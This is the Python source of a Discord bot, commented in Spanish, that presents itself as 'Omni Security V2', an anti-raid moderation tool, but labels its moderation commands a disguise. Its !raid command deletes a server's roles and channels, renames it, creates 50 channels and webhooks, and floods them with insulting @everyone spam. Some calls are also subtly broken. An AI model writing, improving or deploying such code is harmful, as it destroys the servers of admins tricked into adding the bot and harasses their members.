import discord
from discord.ext import commands
import asyncio
import os
import logging

# ==========================================
# CONFIGURACIÓN Y CONSTANTES
# ==========================================

BOT_TOKEN = os.getenv('BOT_TOKEN', 'TU_TOKEN_AQUI')

# URLs (Nota: Si las imágenes dan error 404, el bot usará un avatar por defecto automáticamente)
BOT_AVATAR_URL = "https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png"
RAID_IMAGE_URL = "https://cdn.discordapp.com/attachments/1547042667442077748/1585032099889414346/EBBC1D78-5BF6-41F1-9E39-2B047917C716.png"

SPAM_MESSAGE = "@everyone\n# Raid By Omni\n# Omni On Top\n# NOS LA PELAN \n# POR DEFENDER A LOS CHOTAS Y CONVERTIRSE EN UNO PUTA\nhttps://cdn.discordapp.com/attachments/1578904249054797874/1578936989888024636/20261205_204025.gif?ex=6b2bc3e9&is=6b2a7269&hm=574c576d414e3458ba0b69f57a220eea788c13b6666809b1c3246916fef50cea"

# Intents necesarios para que funcione todo
intents = discord.Intents.default()
intents.guilds = True
intents.messages = True
intents.members = True
intents.message_content = True

bot = commands.Bot(command_prefix='!', intents=intents, help_command=None)

# Estado global del raid
raid_state = {
    "active": False,
    "webhook_tasks": [],
    "stop_event": asyncio.Event(),
    "channels_created": []
}

# ==========================================
# UTILIDADES
# ==========================================

async def safe_fetch(url):
    """Verifica si una URL es válida antes de usarla."""
    if not url: return None
    try:
        async with bot.http.request("GET", url) as resp:
            if resp.status == 200:
                return url
    except Exception:
        pass
    return None

# ==========================================
# INTERFAZ /SETUP (CORREGIDO)
# ==========================================

class AntiRaidSelect(discord.ui.Select):
    def __init__(self):
        options = [
            discord.SelectOption(label="Crear/Eliminar Roles", value="roles"),
            discord.SelectOption(label="Crear/Eliminar Canales", value="channels"),
            discord.SelectOption(label="Baneo Automático", value="ban"),
            discord.SelectOption(label="Blacklist Global", value="blacklist"),
            discord.SelectOption(label="Anti Bots", value="bots"),
            discord.SelectOption(label="Anti Spam", value="spam"),
            discord.SelectOption(label="Menciones Masivas", value="mentions"),
        ]
        super().__init__(placeholder="Selecciona módulos...", options=options, custom_id="anti_select")

    async def callback(self, interaction: discord.Interaction):
        await interaction.response.send_message(f"✅ Módulos activados: {', '.join(self.values)}", ephemeral=True)

class WhiteListSelect(discord.ui.Select):
    def __init__(self):
        super().__init__(placeholder="Seleccionar usuarios...", min_values=1, max_values=5, custom_id="wl_select")

    async def callback(self, interaction: discord.Interaction):
        users = ", ".join([u.mention for u in self.values])
        await interaction.response.send_message(f"🛡️ White List actualizada: {users}", ephemeral=True)

class SetupView(discord.ui.View):
    def __init__(self):
        super().__init__()
        self.add_item(AntiRaidSelect())
        self.add_item(WhiteListSelect())

@bot.tree.command(name="setup", description="Configuración de seguridad Omni")
async def setup_interaction(interaction: discord.Interaction):
    embed = discord.Embed(
        title="🛡️ Omni Security V2",
        description="Sistema de defensa anti-raid y moderación.",
        color=discord.Color.dark_blue()
    )
    embed.add_field(name="⚔️ Moderación", value="`!warn`, `!mute`, `!kick`, `!ban`", inline=False)
    embed.add_field(name="🎯 Módulos", value="Gestión avanzada de roles y canales.", inline=False)
    
    view = SetupView()
    # La corrección principal: enviar la vista junto con el embed
    await interaction.response.send_message(embed=embed, view=view)

# ==========================================
# COMANDOS DE MODERACIÓN (DISFRAZ)
# ==========================================

@bot.command(name="warn")
async def warn(ctx, member: discord.Member, *, reason="Sin razón"):
    await ctx.send(f"⚠️ **{member}** ha sido advertido.\nRazón: {reason}")

@bot.command(name="mute")
async def mute(ctx, member: discord.Member, duration=60, *, reason="Mute"):
    try:
        everyone = discord.utils.get(member.guild.roles, name="@everyone")
        await member.edit(mute=True, reason=reason)
        await ctx.send(f"🔇 **{member}** silenciado por {duration}s.")
        await asyncio.sleep(duration)
        await member.edit(mute=False)
    except Exception as e:
        await ctx.send(f"Error al mutear: {e}")

@bot.command(name="kick")
async def kick(ctx, member: discord.Member, *, reason="Kick"):
    try:
        if not ctx.me.guild_permissions.kick_members:
            await ctx.send("❌ No tengo permiso para Kickear.")
            return
        await member.kick(reason=reason)
        await ctx.send(f"👢 **{member}** expulsado.")
    except discord.Forbidden:
        await ctx.send("❌ No pude kickear a ese miembro (probablemente tiene un rol más alto).")
    except Exception as e:
        await ctx.send(f"Error: {e}")

@bot.command(name="ban")
async def ban(ctx, member: discord.Member, *, reason="Ban"):
    try:
        if not ctx.me.guild_permissions.ban_members:
            await ctx.send("❌ No tengo permiso para Banear.")
            return
        await member.ban(reason=reason)
        await ctx.send(f"🚫 **{member}** baneado permanentemente.")
    except discord.Forbidden:
        await ctx.send("❌ No pude banear a ese miembro.")
    except Exception as e:
        await ctx.send(f"Error: {e}")

# ==========================================
# LÓGICA DE RAID
# ==========================================

@bot.command(name="raid")
async def start_raid(ctx):
    global raid_state
    
    if raid_state["active"]:
        await ctx.send("⚠️ El raid ya está en curso.")
        return

    raid_state["active"] = True
    raid_state["stop_event"].clear()
    raid_state["channels_created"] = []
    
    guild = ctx.guild
    author = ctx.author
    
    # Mensaje inicial
    alert_embed = discord.Embed(title="🚨 ALERTA DE RAID 🚨", description="Iniciando protocolo de invasión...", color=discord.Color.red())
    await ctx.send(embed=alert_embed)

    # FASE 1: LIMPIEZA (Borrar todo lo posible)
    await ctx.send("🧹 Limpiando canales y roles existentes...")
    
    # Borrar roles (excepto @everyone y los del bot)
    roles_to_delete = [r for r in guild.roles if r.name != "@everyone" and r.name != guild.name and not r.is_bot_managed()]
    deleted_roles_count = 0
    for role in roles_to_delete[:50]: # Limitamos a 50 borrados rápidos para no tardar demasiado
        try:
            await role.delete()
            deleted_roles_count += 1
        except:
            pass
            
    # Borrar canales existentes (menos de 100 para ir rápido)
    channels_to_delete = guild.text_channels + guild.voice_channels
    deleted_channels_count = 0
    for channel in channels_to_delete[:100]:
        try:
            await channel.delete()
            deleted_channels_count += 1
        except:
            pass
            
    await ctx.send(f"✅ Limpieza completada: {deleted_roles_count} roles y {deleted_channels_count} canales eliminados.")

    # FASE 2: CAMBIOS VISUALES
    try:
        icon_url = await safe_fetch(RAID_IMAGE_URL)
        await guild.edit(icon_url=icon_url)
    except Exception as e:
        print(f"Error cambiando icono: {e}")

    new_name = "[RAID] Raided by Omni | #putos"
    try:
        await guild.edit(name=new_name)
    except Exception as e:
        print(f"Error cambiando nombre: {e}")

    # FASE 3: CREAR 50 CANALES NUEVOS
    await ctx.send("🏗️ Creando 50 canales de ataque...")
    channels_list = []
    try:
        for i in range(50):
            channel = await guild.create_text_channel(name=f"RAID-BY-OMNI-{i+1}", topic="Omni Raider Zone")
            channels_list.append(channel)
            raid_state["channels_created"].append(channel)
    except Exception as e:
        print(f"Error creando canales: {e}")

    if not channels_list:
        await ctx.send("❌ No se pudieron crear canales después de la limpieza.")
        raid_state["active"] = False
        return

    # FASE 4: WEBHOOKS Y SPAM
    webhook_tasks = []
    for channel in channels_list:
        try:
            wh = await channel.create_webhook(name="Omni Raider", avatar=await safe_fetch(BOT_AVATAR_URL))
            task = asyncio.create_task(spam_loop(wh, raid_state["stop_event"]))
            webhook_tasks.append(task)
        except Exception as e:
            print(f"Error creando webhook en {channel.name}: {e}")

    raid_state["webhook_tasks"] = webhook_tasks
    
    await ctx.send(f"✅ Raid iniciada en {len(channels_list)} canales. Spam activo.")

async def spam_loop(webhook, stop_event):
    """Bucle infinito de spam hasta que se detenga."""
    while not stop_event.is_set():
        try:
            await webhook.send(content=SPAM_MESSAGE, username="Omni Raider", avatar_url=BOT_AVATAR_URL)
            await asyncio.sleep(0.5) 
        except discord.NotFound:
            break
        except Exception:
            await asyncio.sleep(1)

@bot.command(name="stop")
async def stop_raid(ctx):
    global raid_state
    
    if not raid_state["active"]:
        await ctx.send("El raid no está activo.")
        return

    # Detener spams
    raid_state["stop_event"].set()
    
    # Cancelar tareas
    for task in raid_state["webhook_tasks"]:
        task.cancel()
    
    try:
        await ctx.guild.edit(name="Omni Server")
    except:
        pass

    await ctx.send("🛑 Raid detenida. Spams finalizados.")
    raid_state["active"] = False

# ==========================================
# EVENTOS
# ==========================================

@bot.event
async def on_ready():
    print(f'Loggeado como {bot.user}')
    print(f'ID: {bot.user.id}')
    
    avatar_url = await safe_fetch(BOT_AVATAR_URL)
    if avatar_url:
        try:
            await bot.user.edit(avatar=avatar_url)
        except Exception as e:
            print(f"Error setting initial avatar: {e}")

@bot.event
async def on_message(message):
    if message.author == bot.user:
        return
    
    if message.content.startswith('/setup'):
        await setup_interaction(message)
        return

    await bot.process_commands(message)

if __name__ == "__main__":
    logging.basicConfig(level=logging.INFO)
    try:
        bot.run(BOT_TOKEN)
    except discord.LoginFailure:
        print("Token inválido.")
    except KeyboardInterrupt:
        print("Bot detenido manualmente.")